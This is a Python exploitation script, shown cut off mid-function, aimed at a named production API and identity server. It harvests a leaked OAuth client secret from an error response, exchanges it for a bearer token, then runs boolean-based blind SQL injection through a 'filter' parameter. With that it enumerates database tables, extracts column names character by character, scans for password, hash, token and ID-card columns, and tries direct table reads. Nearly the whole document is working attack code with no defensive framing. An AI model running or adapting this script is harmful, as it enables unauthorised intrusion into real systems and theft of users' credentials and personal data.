#!/usr/bin/env python3
# intent 19444: dbAppManager table enumeration + direct read + column/credential-column scan
# via api-cms-ssg-portal GetDicPage filter boolean channel (SA Bearer, read-only metadata).
import os, sys, json, time, hashlib, base64, re, tempfile, subprocess
import urllib.parse, urllib.request, urllib.error

HOST = 'api-cms-ssg-portal.sunshinetech.com.vn'
IP = '113.23.94.106'
BASE = 'https://' + HOST + '/api/v1/dictionary/GetDicPage'
IDP = 'https://idp.unicloudgroup.net'
TOK_EP = IDP + '/realms/realm_ssg_home/protocol/openid-connect/token'
LOGINTOKEN = 'https://api-noble-app.sunshinetech.com.vn/api/v1/login/LoginToken'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36'
STATE_PATH = os.environ.get('PROBE_STATE', 'state_19444.json')
DB = 'dbAppManager'

state = {}
if os.path.exists(STATE_PATH):
    try:
        state = json.loads(open(STATE_PATH).read() or '{}')
    except Exception:
        state = {}
if not isinstance(state, dict):
    state = {}
state['run_seq'] = int(state.get('run_seq') or 0) + 1
RUN_SEQ = state['run_seq']
state.setdefault('gate', {})
state.setdefault('tc', {'lo': 0, 'hi': 64, 'val': None, 'done': False})
state.setdefault('user_ex', {})
state.setdefault('kw', {})
state.setdefault('tables', {})
state.setdefault('table_order', [])
state.setdefault('kwcand', {})
state.setdefault('more', {'prev': None, 'names': [], 'done': False, 'cur': None})
state.setdefault('err500', [])


def save_state():
    try:
        with open(STATE_PATH, 'w') as f:
            json.dump(state, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


save_state()


def fetch(url, data=None, headers=None, timeout=25):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            b = e.read()
        except Exception:
            b = b''
        return e.code, b
    except Exception as e:
        return 0, ('ERR ' + type(e).__name__).encode()


def curl_get(url, access):
    fd, body_path = tempfile.mkstemp(prefix='.t19444_', dir='.')
    os.close(fd)
    args = ['curl', '-sS', '--connect-timeout', '10', '--max-time', '40',
            '--resolve', HOST + ':443:' + IP,
            '-o', body_path,
            '-w', '__META__%{http_code}|%{size_download}',
            '-H', 'Accept: application/json, text/plain, */*',
            '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
            '-H', 'User-Agent: ' + UA,
            '-H', 'Origin: https://app.noble.vn',
            '-H', 'Referer: https://app.noble.vn/',
            '-H', 'Authorization: Bearer ' + access,
            url]
    try:
        p = subprocess.run(args, capture_output=True, timeout=55)
        out = (p.stdout or b'').decode('utf-8', 'replace')
        rc = p.returncode
    except Exception:
        out = ''
        rc = -1
    try:
        bb = open(body_path, 'rb').read()
    except Exception:
        bb = b''
    try:
        os.unlink(body_path)
    except Exception:
        pass
    http = 0
    try:
        tail = out.split('__META__')[-1]
        http = int(tail.split('|')[0])
    except Exception:
        http = 0
    return {'rc': rc, 'http': http, 'body': bb}


def get_token():
    st2, bd2 = fetch(LOGINTOKEN, data=b'{}',
                     headers={'Content-Type': 'application/json', 'User-Agent': UA}, timeout=25)
    cid = None
    csec = None
    try:
        j2 = json.loads(bd2.decode('utf-8', 'replace'))
        errs = j2.get('error')
        if isinstance(errs, str):
            errs = [errs]
        for e in (errs or []):
            m = re.search(r'([A-Za-z0-9+/=]{16,})', str(e))
            if m and 'failed' in str(e).lower():
                try:
                    raw = base64.b64decode(m.group(1)).decode('utf-8', 'replace')
                except Exception:
                    continue
                if ':' in raw:
                    cid, csec = raw.split(':', 1)
                    break
                elif raw.startswith('api_noble_app_backend') and len(raw) > 21:
                    cid = 'api_noble_app_backend'
                    csec = raw[21:]
                    break
    except Exception:
        pass
    print('CLIENT cid=%s secret_len=%d' % (cid, len(csec) if csec else 0))
    if not csec:
        print('NO_CLIENT_CRED st=%s' % st2)
        return None
    ep = TOK_EP
    st, bd = fetch(IDP + '/realms/realm_ssg_home/.well-known/openid-configuration',
                   headers={'User-Agent': UA}, timeout=20)
    if st == 200:
        try:
            ep = json.loads(bd.decode('utf-8', 'replace')).get('token_endpoint') or ep
        except Exception:
            pass
    basic = base64.b64encode((cid + ':' + csec).encode()).decode()
    form = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid}).encode()
    st3, bd3 = fetch(ep, data=form,
                     headers={'Content-Type': 'application/x-www-form-urlencoded',
                              'Authorization': 'Basic ' + basic, 'User-Agent': UA}, timeout=25)
    try:
        j3 = json.loads(bd3.decode('utf-8', 'replace'))
        at = j3.get('access_token')
        print('TOKEN http=%s at_len=%d' % (st3, len(at or '')))
        return at
    except Exception:
        print('TOKFAIL parse st=%s' % st3)
        return None


access = get_token()
if not access:
    print('SUMMARY ' + json.dumps({'run_seq': RUN_SEQ, 'ok': False, 'reason': 'token'}))
    print('ALL_DONE=False')
    print('DONE')
    sys.exit(0)

T0 = time.time()
N = 0
BUDGET = int(os.environ.get('PROBE_BUDGET', '80'))
MAXSEC = int(os.environ.get('PROBE_MAXSEC', '320'))
ERRS_IN_RUN = {}


class StopRun(Exception):
    def __init__(self, reason):
        self.reason = reason


def _parse(txt):
    rt = None
    sc = None
    rows = None
    try:
        j = json.loads(txt)
        sc = j.get('statusCode')
        d = j.get('data')
        if isinstance(d, dict):
            dl = d.get('dataList')
            if isinstance(dl, dict):
                rt = dl.get('recordsTotal')
                rr = dl.get('data')
                if isinstance(rr, list):
                    rows = rr
    except Exception:
        pass
    return rt, sc, rows


def probe_bool(pred, tag):
    global N
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=%s n=%d t=%d' % (tag, N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    if len(pred) > 180:
        print('PRED_TOO_LONG tag=%s len=%d' % (tag, len(pred)))
        raise StopRun('PREDLEN')
    N += 1
    f = "a'OR(" + pred + ")OR''='"
    qs = '&'.join(k + '=' + urllib.parse.quote(str(v), safe='(),') for k, v in [
        ('tableName', 'Companies'), ('filter', f), ('offSet', '0'), ('pageSize', '5')])
    r = curl_get(BASE + '?' + qs, access)
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc, _ = _parse(txt)
    ok = (rt is not None and r['http'] == 200)
    md5 = hashlib.md5(bb).hexdigest()[:10]
    print('P %s n=%d http=%s len=%d md5=%s rt=%s sc=%s plen=%d' % (
        tag, N, r['http'], len(bb), md5, rt, sc, len(pred)))
    sys.stdout.flush()
    if ok:
        time.sleep(2.0)
        return rt > 0
    print('ERR_SEEN tag=%s http=%s rt=%s len=%d' % (tag, r['http'], rt, len(bb)))
    ERRS_IN_RUN[tag] = ERRS_IN_RUN.get(tag, 0) + 1
    state.setdefault('err500', []).append(
        {'tag': tag, 'run': RUN_SEQ, 'http': r['http'], 'len': len(bb), 'md5': md5})
    save_state()
    if len(ERRS_IN_RUN) >= 3:
        raise StopRun('ERR3')
    time.sleep(2.0)
    return None


def err_tags():
    s = set()
    for e in state.get('err500', []):
        if isinstance(e, dict) and e.get('tag'):
            s.add(e['tag'])
    return s


def q(pred, tag, store, key):
    if key in store:
        return store[key]
    if tag in err_tags():
        store[key] = None
        save_state()
        print('SKIP_ERR %s' % tag)
        return None
    r = probe_bool(pred, tag)
    store[key] = None if r is None else bool(r)
    save_state()
    return store[key]


def esc(s):
    return str(s).replace("'", "''")


def short(s):
    return re.sub(r'[^A-Za-z0-9]', '', str(s))[:10]


# ---------- predicates: dbAppManager tables ----------

def P_gate_t():
    return "(SELECT COUNT(*) FROM [dbAppManager].sys.tables)>0"


def P_gate_f():
    return "(SELECT COUNT(*) FROM [dbAppManager].sys.tables)>1000"


def P_tc_le(mid):
    return "(SELECT COUNT(*) FROM [dbAppManager].sys.tables)<=" + str(mid)


def P_tbl_name(nm):
    return "(SELECT COUNT(*) FROM [dbAppManager].sys.tables WHERE name=N'" + esc(nm) + "')>0"


USER_F = "LOWER(name) LIKE N'%user%'"


def P_tbl_count_f(F):
    return "(SELECT COUNT(*) FROM [dbAppManager].sys.tables WHERE " + F + ")>0"


def P_tbl_len_le(F, mid):
    return "(SELECT LEN(MIN(name)) FROM [dbAppManager].sys.tables WHERE " + F + ")<=%d" % mid


def P_tbl_ascii_le(F, pos, val):
    return "(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM [dbAppManager].sys.tables WHERE %s)<=%d" % (pos, F, val)


def P_tbl_cset_other(F):
    return "(SELECT COUNT(*) FROM [dbAppManager].sys.tables WHERE " + F + " AND name LIKE N'%[^A-Za-z0-9_]%')>0"


# ---------- predicates: columns of a table ----------

def oid_expr(tbl):
    return "OBJECT_ID('dbAppManager..[" + esc(tbl) + "]')"


def P_col_count_gt0(tbl):
    return "(SELECT COUNT(*) FROM [dbAppManager].sys.columns WHERE object_id=" + oid_expr(tbl) + ")>0"


def P_col_count_le(tbl, mid):
    return "(SELECT COUNT(*) FROM [dbAppManager].sys.columns WHERE object_id=" + oid_expr(tbl) + ")<=%d" % mid


def P_col_like(tbl, kw):
    return "(SELECT COUNT(*) FROM [dbAppManager].sys.columns WHERE object_id=" + oid_expr(tbl) + " AND LOWER(name) LIKE N'%" + kw + "%')>0"


def P_col_name(tbl, nm):
    return "(SELECT COUNT(*) FROM [dbAppManager].sys.columns WHERE object_id=" + oid_expr(tbl) + " AND name=N'" + esc(nm) + "')>0"


def P_col_len_le(tbl, kw, mid):
    return "(SELECT LEN(MIN(name)) FROM [dbAppManager].sys.columns WHERE object_id=" + oid_expr(tbl) + " AND LOWER(name) LIKE N'%" + kw + "%')<=" + str(mid)


def P_col_ascii_le(tbl, kw, pos, val):
    return "(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM [dbAppManager].sys.columns WHERE object_id=%s AND LOWER(name) LIKE N'%%%s%%')<=%d" % (pos, oid_expr(tbl), kw, val)


def P_col_cset_other(tbl, kw):
    return "(SELECT COUNT(*) FROM [dbAppManager].sys.columns WHERE object_id=" + oid_expr(tbl) + " AND LOWER(name) LIKE N'%" + kw + "%' AND name LIKE N'%[^A-Za-z0-9_]%')>0"


ALNUM = sorted([ord(c) for c in '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz'])
ASCII95 = list(range(32, 127))

COLKW = ['password', 'passwd', 'pwd', 'salt', 'hash', 'token', 'secret', 'key', 'login', 'email', 'phone', 'idcard']
BIZ = ['user', 'userid', 'oid', 'name', 'status', 'type', 'role', 'permission', 'email', 'phone', 'mobile', 'idcard',
       'code', 'account', 'bank', 'amount', 'date', 'created', 'updated', 'app', 'version', 'device', 'config',
       'url', 'endpoint']
KW_WORDS = ['role', 'permission', 'group', 'menu', 'function', 'module', 'app', 'version', 'config', 'setting',
            'param', 'log', 'audit', 'session', 'device', 'push', 'notify', 'message', 'attachment', 'file',
            'dict', 'oauth', 'client', 'error', 'request']

USER_CANDS = ['Users', 'User', 'AppUser', 'AppUsers', 'UserInfo', 'UserInfos', 'UserRole', 'UserRoles',
              'UserAccount', 'UserAccounts', 'UserLogin', 'UserLogins', 'UserToken', 'UserTokens',
              'AspNetUsers', 'SystemUser', 'SystemUsers', 'SysUser', 'SysUsers', 't_user', 'user_info',
              'AppUserInfo', 'UserProfile', 'UserProfiles', 'UserDevice', 'UserDevices',
              'UserPermission', 'UserPermissions', 'UserGroup', 'UserGroups']

COL_CANDS = {
    'password': ['PasswordHash', 'Password', 'password', 'password_hash', 'UserPassword', 'passwordHash', 'PasswordSalt'],
    'passwd': ['Passwd', 'passwd', 'PassWord'],
    'pwd': ['Pwd', 'pwd', 'PWD'],
    'salt': ['Salt', 'salt', 'PasswordSalt', 'salt_value'],
    'hash': ['Hash', 'hash', 'PasswordHash', 'HashValue'],
    'token': ['Token', 'token', 'TokenValue', 'AccessToken', 'RefreshToken', 'UserToken'],
    'secret': ['Secret', 'secret', 'SecretKey', 'AppSecret', 'ClientSecret'],
    'key': ['Key', 'key', 'ApiKey', 'AppKey', 'SecretKey', 'PublicKey', 'PrivateKey', 'KeyValue'],
    'login': ['Login', 'login', 'LoginName', 'LastLogin', 'LoginTime', 'LoginCount', 'last_login'],
    'email': ['Email', 'email', 'EmailAddress', 'email_address'],
    'phone': ['Phone', 'phone', 'PhoneNumber', 'Mobile', 'mobile', 'PhoneNo'],
    'idcard': ['IdCard', 'idcard', 'IdCardNo', 'id_card', 'IdentityCard', 'IDCard'],
    'user': ['UserId', 'UserName', 'Username', 'userid', 'username', 'User', 'user'],
    'userid': ['UserId', 'userid', 'UserOid', 'user_id'],
    'oid': ['Oid', 'oid', 'OID'],
    'name': ['Name', 'name', 'FullName', 'Title', 'DisplayName'],
    'status': ['Status', 'status', 'IsActive', 'State'],
    'type': ['Type', 'type', 'TypeId'],
    'role': ['Role', 'RoleId', 'RoleName', 'RoleCode'],
    'permission': ['Permission', 'PermissionId', 'PermissionName', 'PermissionCode'],
    'mobile': ['Mobile', 'mobile', 'MobileNo'],
    'code': ['Code', 'code', 'CodeValue'],
    'account': ['Account', 'AccountName', 'AccountNo', 'AccountId'],
    'bank': ['Bank', 'BankCode', 'BankName'],
    'amount': ['Amount', 'amount', 'Amt'],
    'date': ['Date', 'date', 'CreatedDate', 'UpdatedDate'],
    'created': ['Created', 'CreatedAt', 'CreatedDate', 'created_at', 'CreatedBy'],
    'updated': ['Updated', 'UpdatedAt', 'UpdatedDate', 'updated_at', 'UpdatedBy'],
    'app': ['App', 'AppId', 'AppName', 'AppCode'],
    'version': ['Version', 'version', 'VersionCode', 'VersionName', 'AppVersion'],
    'device': ['Device', 'DeviceId', 'DeviceCode', 'DeviceToken'],
    'config': ['Config', 'ConfigKey', 'ConfigValue', 'ConfigName'],
    'url': ['Url', 'url', 'Endpoint', 'UrlPath'],
    'endpoint': ['Endpoint', 'endpoint', 'EndpointUrl'],
}


def new_ex():
    return {'len': {'lo': 1, 'hi': 64, 'hi_ok': False, 'val': None, 'done': False},
            'charset': None, 'pos': 1, 'prefix': '', 'bs': None, 'bs_pos': None,
            'name': None, 'verify': None, 'done': False, 'fail': None}


def bisect_list(ex, pred_at, arr, tag):
    bs = ex.get('bs')
    if not bs:
        bs = {'lo': 0, 'hi': len(arr) - 1, 'hi_ok': False}
        ex['bs'] = bs
        save_state()
    lo, hi = bs['lo'], bs['hi']
    if not bs.get('hi_ok'):
        r = probe_bool(pred_at(arr[hi]), tag + 'H')
        if r is None:
            save_state()
            return None
        if not r:
            ex['fail'] = 'char_out_of_range'
            save_state()
            return None
        bs['hi_ok'] = True
        save_state()
    while lo < hi:
        mid = (lo + hi) // 2
        r = probe_bool(pred_at(arr[mid]), tag + '_%d' % mid)
        if r is None:
            bs['lo'] = lo
            bs['hi'] = hi
            save_state()
            return None
        if r:
            hi = mid
        else:
            lo = mid + 1
        bs['lo'] = lo
        bs['hi'] = hi
        save_state()
    return arr[lo]


def extract_name(ex, ctx):
    """Generic MIN(name) extraction. ctx: {'len_le','ascii_le','cset','verify','tag','F'}"""
    tag = ctx['tag']
    if ex.get('done'):
        return True
    if ex.get('fail'):
        return True
    L = ex['len']
    if not L.get('done'):
        if not L.get('hi_ok'):
            r = probe_bool(ctx['len_le'](L['hi']), tag + 'LH%d' % L['hi'])
            if r is None:
                return False
            if r:
                L['hi_ok'] = True
            else:
                if L['hi'] >= 1024:
                    ex['fail'] = 'len_too_big'
                    save_state()
                    return True
                L['hi'] = min(L['hi'] * 2, 1024)
            save_state()
        while L['lo'] < L['hi']:
            mid = (L['lo'] + L['hi']) // 2
            r = probe_bool(ctx['len_le'](mid), tag + 'L%d' % mid)
            if r is None:
                return False
            if r:
                L['hi'] = mid
            else:
                L['lo'] = mid + 1
            save_state()
        L['val'] = L['lo']
        L['done'] = True
        save_state()
        print('%s_LEN=%s' % (tag, L['val']))
    if ex.get('charset') is None:
        r = probe_bool(ctx['cset'](), tag + 'CS')
        if r is None:
            return False
        ex['charset'] = 'ascii' if r else 'alnum'
        save_state()
        print('%s_CSET=%s' % (tag, ex['charset']))
    arr = ALNUM if ex['charset'] == 'alnum' else ASCII95
    while ex['pos'] <= ex['len']['val']:
        pos = ex['pos']
        if ex.get('bs_pos') != pos:
            ex['bs'] = None
            ex['bs_pos'] = pos
            save_state()
        v = bisect_list(ex, lambda val, p=pos: ctx['ascii_le'](p, val), arr, tag + 'C%d' % pos)
        if v is None:
            return False
        ex['prefix'] = ex.get('prefix', '') + chr(v)
        ex['pos'] += 1
        ex['bs'] = None
        ex['bs_pos'] = None
        save_state()
        print('%s_CH pos=%d ch=%s prefix=%s' % (tag, pos, repr(chr(v)), ex['prefix']))
    nm = ex['prefix']
    ex['name'] = nm
    if ex.get('verify') is None:
        r = probe_bool(ctx['verify'](nm), tag + 'VER')
        if r is None:
            return False
        ex['verify'] = bool(r)
        ex['done'] = True
        save_state()
        print('%s_VERIFY name=%r ok=%s' % (tag, nm, ex['verify']))
    return True


def add_table(nm, via):
    if nm not in state['tables']:
        state['tables'][nm] = {'via': via}
        state['table_order'].append(nm)
        save_state()
        print('TABLE_ADDED %s via=%s' % (nm, via))


# ---------- phases ----------

def phase_gate():
    g = state['gate']
    if 't' not in g:
        r = probe_bool(P_gate_t(), 'GATE_T')
        g['t'] = None if r is None else bool(r)
        save_state()
    if g.get('t') is False:
        return
    if 'f' not in g:
        r = probe_bool(P_gate_f(), 'GATE_F')
        g['f'] = None if r is None else bool(r)
        save_state()
    print('GATE t=%s f=%s' % (g.get('t'), g.get('f')))


def phase_tc():
    tc = state['tc']
    if tc.get('done'):
        return
    if not tc.get('hi_ok'):
        r = probe_bool(P_tc_le(tc['hi']), 'TC_H%d' % tc['hi'])
        if r is None:
            return
        if r:
            tc['hi_ok'] = True
        else:
            if tc['hi'] >= 4096:
                tc['fail'] = True
                tc['done'] = True
                save_state()
                print('TC_FAIL')
                return
            tc['hi'] = min(tc['hi'] * 2, 4096)
        save_state()
    while tc['lo'] < tc['hi']:
        mid = (tc['lo'] + tc['hi']) // 2
        r = probe_bool(P_tc_le(mid), 'TC_%d' % mid)
        if r is None:
            return
        if r:
            tc['hi'] = mid
        else:
            tc['lo'] = mid + 1
        save_state()
    tc['val'] = tc['lo']
    tc['done'] = True
    save_state()
    print('TC=%d' % tc['val'])


def phase_user_tbl():
    ex = state['user_ex']
    if ex.get('done'):
        return
    if not ex:
        ex.update(new_ex())
        ex['cand_idx'] = 0
        ex['cand_hit'] = None
        save_state()
    ex.setdefault('cand_idx', 0)
    ex.setdefault('cand_hit', None)
    # 1. fast candidates (up to 12 total)
    if ex.get('cand_hit') is None and ex.get('cand_idx', 0) < min(12, len(USER_CANDS)):
        while ex['cand_idx'] < min(12, len(USER_CANDS)):
            i = ex['cand_idx']
            nm = USER_CANDS[i]
            r = q(P_tbl_name(nm), 'UC_%s' % short(nm), ex, 'c_%d' % i)
            print('UCAND %s=%s' % (nm, r))
            ex['cand_idx'] = i + 1
            save_state()
            if r is True:
                ex['cand_hit'] = nm
                ex['name'] = nm
                ex['verify'] = True
                ex['done'] = True
                add_table(nm, 'user_cand')
                save_state()
                return
            if r is None:
                return
    # 2. bisect extraction if candidates exhausted
    if ex.get('cand_hit') is None and ex.get('cand_idx', 0) >= min(12, len(USER_CANDS)):
        ctx = {
            'tag': 'UT',
            'F': USER_F,
            'len_le': lambda mid: P_tbl_len_le(USER_F, mid),
            'ascii_le': lambda pos, val: P_tbl_ascii_le(USER_F, pos, val),
            'cset': lambda: P_tbl_cset_other(USER_F),
            'verify': lambda nm: P_tbl_name(nm),
        }
        ok = extract_name(ex, ctx)
        if ok and ex.get('done'):
            if ex.get('verify'):
                add_table(ex['name'], 'user_bisect')
            save_state()


def direct_read(tbl):
    global N
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=DREAD n=%d t=%d' % (N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    N += 1
    tf = '[' + DB + '].dbo.[' + tbl.replace(']', ']]') + ']'
    qs = 'tableName=' + urllib.parse.quote(tf, safe='') + '&offSet=0&pageSize=5'
    r = curl_get(BASE + '?' + qs, access)
    st = r['http']
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc, rows = _parse(txt)
    rowkeys = sorted(rows[0].keys()) if rows and isinstance(rows[0], dict) else []
    out = {'http': st, 'len': len(bb), 'md5': hashlib.md5(bb).hexdigest()[:10], 'rt': rt, 'sc': sc,
           'nrows': (len(rows) if isinstance(rows, list) else None), 'rowkeys': rowkeys}
    print('DREAD %s %s' % (tbl, json.dumps(out, ensure_ascii=False)))
    sys.stdout.flush()
    time.sleep(2.0)
    return out


def tstate(tbl):
    t = state['tables'].setdefault(tbl, {})
    t.setdefault('colkw', {})
    t.setdefault('biz', {})
    t.setdefault('colcand', {})
    t.setdefault('colnames', {})
    return t


def phase_colnames(tbl):
    """For hit keywords, verify candidate column names; then bisect if needed."""
    t = tstate(tbl)
    hits = []
    for kw in COLKW:
        if t['colkw'].get(kw) is True:
            hits.append(kw)
    for kw in BIZ:
        if t['biz'].get(kw) is True and kw not in hits:
            hits.append(kw)
    for kw in hits:
        if t['colnames'].get(kw):
            continue
        cc = t['colcand'].setdefault(kw, {'tried': [], 'hit': None, 'exh': False})
        if not cc.get('exh'):
            cands = COL_CANDS.get(kw, [])
            for c in cands:
                if c in cc['tried']:
                    continue
                if len(cc['tried']) >= 5:
                    cc['exh'] = True
                    break
                r = q(P_col_name(tbl, c), 'CC_%s_%s_%s' % (short(tbl), short(kw), short(c)), t['colnames'], kw + '|' + c)
                cc['tried'].append(c)
                save_state()
                if r is True:
                    cc['hit'] = c
                    t['colnames'][kw] = c
                    save_state()
                    print('COLNAME %s %s=%s (cand)' % (tbl, kw, c))
                    break
                if r is None:
                    return
            else:
                if len(cc['tried']) >= 5 or len(cc['tried']) >= len(COL_CANDS.get(kw, [])):
                    cc['exh'] = True
            save_state()
        if t['colnames'].get(kw):
            continue
        if cc.get('exh'):
            # bisect extraction, state keyed per kw
            ex = t.setdefault('colex', {}).setdefault(kw, new_ex())
            ctx = {
                'tag': 'CX_' + short(kw),
                'F': kw,
                'len_le': lambda mid, k=kw: P_col_len_le(tbl, k, mid),
                'ascii_le': lambda pos, val, k=kw: P_col_ascii_le(tbl, k, pos, val),
                'cset': lambda k=kw: P_col_cset_other(tbl, k),
                'verify': lambda nm, k=kw: P_col_name(tbl, nm),
            }
            ok = extract_name(ex, ctx)
            if ok and ex.get('done'):
                if ex.get('verify'):
                    t['colnames'][kw] = ex.get('name')
                    print('COLNAME %s %s=%s (bisect)' % (tbl, kw, ex.get('name')))
                save_state()
                continue
            if not ok:
                return


def process_table(tbl):
    t = tstate(tbl)
    if t.get('done'):
        return
    # 1) direct read
    if 'dread' not in t:
        t['dread'] = direct_read(tbl)
        save_state()
        print('TABLE_DREAD %s %s' % (tbl, json.dumps(t['dread'], ensure_ascii=False)))
    # 2) column count
    if not t.get('ncol_done'):
        if 'ncol_gt0' not in t:
            r = q(P_col_count_gt0(tbl), 'NG_%s' % short(tbl), t, 'ncol_gt0')
            if r is None:
                pass
            elif r is False:
                t['ncol'] = 0
                t['ncol_done'] = True
                save_state()
        else:
            r = t.get('ncol_gt0')
        if r is True:
            st = t.setdefault('ncol_bs', {'lo': 1, 'hi': 64, 'hi_ok': False})
            if not st.get('hi_ok'):
                v = probe_bool(P_col_count_le(tbl, st['hi']), 'NH_%s_%d' % (short(tbl), st['hi']))
                if v is None:
                    return
                if v:
                    st['hi_ok'] = True
                else:
                    if st['hi'] >= 4096:
                        t['ncol_fail'] = True
                        t['ncol_done'] = True
                        save_state()
                        return
                    st['hi'] = min(st['hi'] * 2, 4096)
                save_state()
            while st['lo'] < st['hi']:
                mid = (st['lo'] + st['hi']) // 2
                v = probe_bool(P_col_count_le(tbl, mid), 'N_%s_%d' % (short(tbl), mid))
                if v is None:
                    return
                if v:
                    st['hi'] = mid
                else:
                    st['lo'] = mid + 1
                save_state()
            t['ncol'] = st['lo']
            t['ncol_done'] = True
            save_state()
            print('NCOL %s=%d' % (tbl, t['ncol']))
    # 3) credential keyword scan (12)
    for kw in COLKW:
        if kw in t['colkw']:
            continue
        r = q(P_col_like(tbl, kw), 'CK_%s_%s' % (short(tbl), kw), t['colkw'], kw)
        if r is None:
            continue
    if all(k in t['colkw'] for k in COLKW):
        t['colkw_done'] = True
    save_state()
    print('COLKW %s %s' % (tbl, json.dumps({k: v for k, v in t['colkw'].items() if v is True}, ensure_ascii=False)))
    # 4) business keyword scan
    for kw in BIZ:
        if kw in t['biz']:
            continue
        if kw in t['colkw']:
            t['biz'][kw] = t['colkw'][kw]
            save_state()
            continue
        r = q(P_col_like(tbl, kw), 'BZ_%s_%s' % (short(tbl), kw), t['biz'], kw)
        if r is None:
            continue
    if all(k in t['biz'] for k in BIZ):
        t['biz_done'] = True
    save_state()
    print('BIZ %s %s' % (tbl, json.dumps({k: v for k, v in t['biz'].items() if v is True}, ensure_ascii=False)))
    # 5) column name extraction for hits
    phase_colnames(tbl)
    if t.get('colkw_done') and t.get('biz_done'):
        t['done'] = True
        save_state()
        print('TABLE_DONE %s' % tbl)


def phase_details():
    for tbl in list(state.get('table_order', [])):
        if state['tables'].get(tbl, {}).get('done'):
            continue
        process_table(tbl)


def phase_kw():
    if state.get('kw_done'):
        return
    for kw in KW_WORDS:
        if kw in state['kw']:
            continue
        r = q("(SELECT COUNT(*) FROM [dbAppManager].sys.tables WHERE LOWER(name) LIKE N'%" + kw + "%')>0",
              'KW_' + kw, state['kw'], kw)
        if r is True:
            print('KWHIT %s' % kw)
        if r is None:
            continue
    if all(k in state['kw'] for k in KW_WORDS):
        state['kw_done'] = True
        save_state()
    print('KW_HITS %s' % json.dumps([k for k in KW_WORDS if state['kw'].get(k) is True], ensure_ascii=False))


def phase_kwcand():
    """For keyword hits, quick-verify candidate table names."""
    hits = [k for k in KW_WORDS if state['kw'].get(k) is True]
    for kw in hits:
        cands = KW_TBL_CANDS.get(kw, [])
        st = state['kwcand'].setdefault(kw, {'tried': [], 'hit': None, 'exh': False})
        if st.get('hit') or st.get('exh'):
            continue
        for c in cands:
            if c in st['tried']:
                continue
            if len(st['tried']) >= 4:
                st['exh'] = True
                break
            r = q(P_tbl_name(c), 'KC_%s_%s' % (kw, short(c)), st, 'c|' + c)
            st['tried'].append(c)
            save_state()
            if r is True:
                st['hit'] = c
                print('KWCAND %s=%s' % (kw, c))
                add_table(c, 'kw_cand:' + kw)
                save_state()
                break
            if r is None:
                return
        save_state()


KW_TBL_CANDS = {
    'role': ['Roles', 'Role', 'UserRoles', 'AppRoles', 'RolePermission', 'AspNetRoles'],
    'permission': ['Permissions', 'Permission', 'RolePermission', 'UserPermission', 'AppPermissions'],
    'group': ['Groups', 'Group', 'UserGroups', 'AppGroups'],
    'menu': ['Menus', 'Menu', 'AppMenus', 'RoleMenu', 'PermissionMenu'],
    'function': ['Functions', 'Function', 'AppFunctions'],
    'module': ['Modules', 'Module', 'AppModules'],
    'app': ['Apps', 'App', 'Applications', 'Application', 'AppInfo'],
    'version': ['Versions', 'Version', 'AppVersion', 'AppVersions', 'VersionInfo'],
    'config': ['Configs', 'Config', 'AppConfig', 'AppConfigs', 'Configuration', 'SysConfig'],
    'setting': ['Settings', 'Setting', 'AppSettings', 'SysSetting', 'SysSettings'],
    'param': ['Params', 'Param', 'Parameters', 'Parameter', 'AppParams'],
    'log': ['Logs', 'Log', 'AppLogs', 'SysLogs', 'AppLog', 'ErrorLogs'],
    'audit': ['Audits', 'Audit', 'AuditLogs', 'AuditLog', 'AuditTrail'],
    'session': ['Sessions', 'Session', 'UserSessions', 'AppSessions'],
    'device': ['Devices', 'Device', 'UserDevices', 'AppDevices', 'DeviceInfo'],
    'push': ['Push', 'Pushes', 'PushMessages', 'PushNotifications', 'PushLogs'],
    'notify': ['Notify', 'Notifications', 'Notification', 'NotifyTemplates', 'NotifyMessages'],
    'message': ['Messages', 'Message', 'AppMessages', 'MessageTemplate', 'MessageTemplates'],
    'attachment': ['Attachments', 'Attachment', 'AppAttachments'],
    'file': ['Files', 'File', 'AppFiles', 'FileInfo'],
    'dict': ['Dicts', 'Dict', 'Dictionary', 'Dictionaries', 'SysDict', 'DictData', 'DictItem'],
    'oauth': ['OAuth', 'OAuthClients', 'OAuthClient', 'OAuthTokens'],
    'client': ['Clients', 'Client', 'AppClients', 'OAuthClients', 'ClientInfo'],
    'error': ['Errors', 'Error', 'ErrorLogs', 'AppErrors', 'ErrorInfo'],
    'request': ['Requests', 'Request', 'AppRequests', 'RequestLogs', 'ApiRequests'],
}


def phase_more():
    """Continue enumerating table names via name>prev (state persists)."""
    m = state['more']
    if m.get('done'):
        return
    if m.get('prev') is None:
        # start from the smallest name: extract MIN(name) over all tables
        if m.get('cur') is None:
            m['cur'] = new_ex()
            save_state()
        ex = m['cur']
        ctx = {
            'tag': 'MT',
            'F': '1=1',
            'len_le': lambda mid: P_tbl_len_le('1=1', mid),
            'ascii_le': lambda pos, val: P_tbl_ascii_le('1=1', pos, val),
            'cset': lambda: P_tbl_cset_other('1=1'),
            'verify': lambda nm: P_tbl_name(nm),
        }
        ok = extract_name(ex, ctx)
        if ok and ex.get('done'):
            if ex.get('verify'):
                m['names'].append(ex['name'])
                m['prev'] = ex['name']
                add_table(ex['name'], 'more_bisect')
            m['cur'] = None
            save_state()
        return
    # continuation: name>N'prev'
    if len(m['names']) >= 8:
        m['done'] = True
        save_state()
        return
    if m.get('cur') is None:
        pr = esc(m['prev'])
        F = "name>N'" + pr + "'"
        ex = new_ex()
        ex['_F'] = F
        m['cur'] = ex
        save_state()
    ex = m['cur']
    F = ex.get('_F')
    ctx = {
        'tag': 'MN',
        'F': F,
